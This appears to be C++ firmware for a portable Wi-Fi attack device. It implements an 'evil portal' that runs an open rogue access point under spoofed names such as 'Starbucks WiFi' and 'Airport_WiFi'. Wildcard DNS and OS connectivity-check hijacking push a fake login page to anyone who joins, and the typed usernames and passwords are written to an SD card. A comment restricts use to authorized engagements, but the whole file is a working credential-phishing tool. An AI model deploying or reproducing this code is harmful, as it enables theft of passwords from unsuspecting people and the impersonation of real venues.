// =============================================================================
//  evil_portal.cpp - authorized captive-portal credential capture.
//
//  Stands up an open SoftAP + wildcard DNS + web server. Any client that joins
//  and opens a browser is redirected to a configurable login page; submitted
//  values are logged to SD with timestamp + client IP/MAC.
//
//  *** RoE NOTE ***  This is a social-engineering tool. Only run it where your
//  signed engagement authorizes an open rogue AP and credential capture, with
//  the SSID/pretext agreed in scope. Gated behind gFlags.allowPortal.
// =============================================================================
#include "modules.h"
#include "../ui.h"
#include "../sdlog.h"
#include "../config.h"
#include <WiFi.h>
#include <SD.h>
#include <DNSServer.h>
#include <WebServer.h>
#include "../rtcclock.h"
#include "../session.h"

namespace mod {

static DNSServer  s_dns;
static WebServer  s_web(80);
static String     s_logPath;
static String     s_html;          // page served to clients (built-in or from SD)
static volatile uint32_t s_caps = 0;

// Minimal, neutral "network login" template. Swap the HTML for your engagement-
// approved pretext page (load from SD /cardops/portal/index.html if present).
static const char* kPage =
  "<!doctype html><html><head><meta name=viewport "
  "content='width=device-width,initial-scale=1'><title>WiFi Login</title>"
  "<style>body{font-family:sans-serif;max-width:360px;margin:40px auto;padding:0 16px}"
  "input{width:100%;padding:10px;margin:8px 0;box-sizing:border-box}"
  "button{width:100%;padding:12px;background:#07f;color:#fff;border:0}</style></head>"
  "<body><h2>Sign in to continue</h2>"
  "<form method=POST action=/login>"
  "<input name=u placeholder='Username or email' autocomplete=username>"
  "<input name=p type=password placeholder='Password' autocomplete=current-password>"
  "<button>Connect</button></form></body></html>";

static void handleRoot()   { s_web.send(200, "text/html", s_html.length() ? s_html : String(kPage)); }

// Pick a pretext page: operator HTML from /cardops/portal/*.html, or built-in.
// A custom page must POST its username/password fields as `u` and `p` to /login.
static void choosePage() {
  s_html = "";
  if (!sdlog::begin() || !SD.exists(LOG_ROOT "/portal")) return;
  std::vector<String> files, paths;
  File dir = SD.open(LOG_ROOT "/portal");
  if (dir) {
    for (File e = dir.openNextFile(); e; e = dir.openNextFile()) {
      String n = e.name();
      if (n.endsWith(".html") || n.endsWith(".htm")) {
        files.push_back(n.substring(n.lastIndexOf('/') + 1));
        paths.push_back(e.path() ? String(e.path()) : (String(LOG_ROOT "/portal/") + n));
      }
      e.close();
    }
    dir.close();
  }
  if (files.empty()) return;
  std::vector<String> menu = files; menu.push_back("Built-in page");
  int s = ui::menu("Portal page", menu);
  if (s < 0 || s >= (int)paths.size()) return;   // built-in
  File f = SD.open(paths[s], FILE_READ);
  if (f) { while (f.available() && s_html.length() < 24000) s_html += (char)f.read(); f.close(); }
}

static void handleLogin() {
  String u = s_web.arg("u");
  String p = s_web.arg("p");
  String ip = s_web.client().remoteIP().toString();
  String line = clk::stamp() + "," + ip + ",\"" + u + "\",\"" + p + "\"";
  sdlog::appendLine(s_logPath, line);
  session::bump("portal_creds");
  s_caps++;
  // Send them onward so the pretext stays believable.
  s_web.send(200, "text/html",
             "<html><body><h3>Connecting...</h3>"
             "<meta http-equiv=refresh content='2;url=http://connectivitycheck.gstatic.com'>"
             "</body></html>");
}

static void handleCaptive() {
  // Trigger OS captive-portal detection: 302 everything to root.
  s_web.sendHeader("Location", String("http://") + WiFi.softAPIP().toString(), true);
  s_web.send(302, "text/plain", "");
}

void evilPortal() {
  if (!gFlags.allowPortal) {
    ui::confirm("Portal disabled",
                "Enable 'Portal' in",
                "Settings (RoE gate).");
    return;
  }

  // SSID prompt (reuse menu with a few common pretext options + keep-current)
  std::vector<String> ssids = {
    "Free_WiFi", "Guest", "Airport_WiFi", "Starbucks WiFi", "Conference-Guest" };
  int si = ui::menu("Portal SSID", ssids);
  if (si < 0) return;
  String ssid = ssids[si];

  choosePage();   // operator HTML from /cardops/portal/ or built-in

  if (!ui::confirm("Start rogue AP?",
                   ("SSID: " + ssid).c_str(),
                   "Authorized SE only")) return;

  WiFi.mode(WIFI_AP);
  WiFi.softAP(ssid.c_str());      // open network
  IPAddress ip = WiFi.softAPIP();
  s_dns.start(53, "*", ip);        // catch-all DNS

  s_web.on("/", handleRoot);
  s_web.on("/login", HTTP_POST, handleLogin);
  // common OS connectivity-check endpoints -> force the portal to pop
  s_web.on("/generate_204", handleCaptive);
  s_web.on("/hotspot-detect.html", handleRoot);
  s_web.on("/ncsi.txt", handleCaptive);
  s_web.onNotFound(handleCaptive);
  s_web.begin();

  s_caps = 0;
  s_logPath = sdlog::uniquePath("portal", "csv");
  sdlog::appendLine(s_logPath, "time,client_ip,user,pass");

  ui::LogPane pane("Captive portal");
  pane.push("SSID " + ssid);
  pane.push("IP " + ip.toString());
  pane.push("log -> " + s_logPath);

  uint32_t lastStat = 0, lastCaps = 0;
  for (;;) {
    if (pane.pumpExit()) break;
    s_dns.processNextRequest();
    s_web.handleClient();
    if (s_caps != lastCaps) {
      pane.push("CAPTURE #" + String(s_caps));
      lastCaps = s_caps;
    }
    if (millis() - lastStat > 500) {
      pane.status("clients:" + String(WiFi.softAPgetStationNum()) +
                  " caps:" + String(s_caps) + "  `=back");
      lastStat = millis();
    }
    delay(2);
  }

  s_web.stop();
  s_dns.stop();
  WiFi.softAPdisconnect(true);
  ui::toast("Portal stopped", 900);
}

}  // namespace mod
